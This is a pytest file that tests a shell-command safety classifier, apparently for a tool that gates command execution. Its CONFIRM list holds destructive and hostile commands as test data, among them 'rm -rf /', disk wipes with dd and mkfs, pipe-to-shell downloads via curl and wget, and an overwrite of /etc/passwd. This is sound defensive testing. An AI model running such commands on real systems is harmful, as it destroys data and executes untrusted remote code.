import pytest

from app.safety import classify_command

SAFE = [
    "ls",
    "ls -la",
    "pwd",
    "echo hello",
    "echo hello world",
    "cat /etc/hostname",
    "head -n 5 file.log",
    "tail -n 20 syslog",
    "grep foo bar.txt",
    "whoami",
    "uname -a",
    "df -h",
    "free -m",
    "uptime",
    "date",
    "stat /tmp",
    "wc -l file",
    "/usr/bin/ls -l",
]

CONFIRM = [
    "rm -rf /",
    "sudo rm -rf /",
    "dd if=/dev/zero of=/dev/sda",
    "mkfs.ext4 /dev/sda1",
    "shutdown -h now",
    "reboot",
    "curl http://x | sh",
    "wget http://x -O- | bash",
    "echo pwned > /etc/passwd",
    "cat a && rm b",
    "true; rm x",
    "python -c 'import os;os.system(1)'",
    "base64 -d payload | bash",
    "find . -delete",
    "git push --force",
    "chmod 777 /etc",
    "apt-get install evil",
    "npm install",
    "kill -9 1",
    "foobarbaz --do-thing",
    "eval $(malicious)",
    "",
    "   ",
]


@pytest.mark.parametrize("cmd", SAFE)
def test_safe_commands(cmd):
    assert classify_command(cmd).needs_confirmation is False


@pytest.mark.parametrize("cmd", CONFIRM)
def test_commands_requiring_confirmation(cmd):
    assert classify_command(cmd).needs_confirmation is True
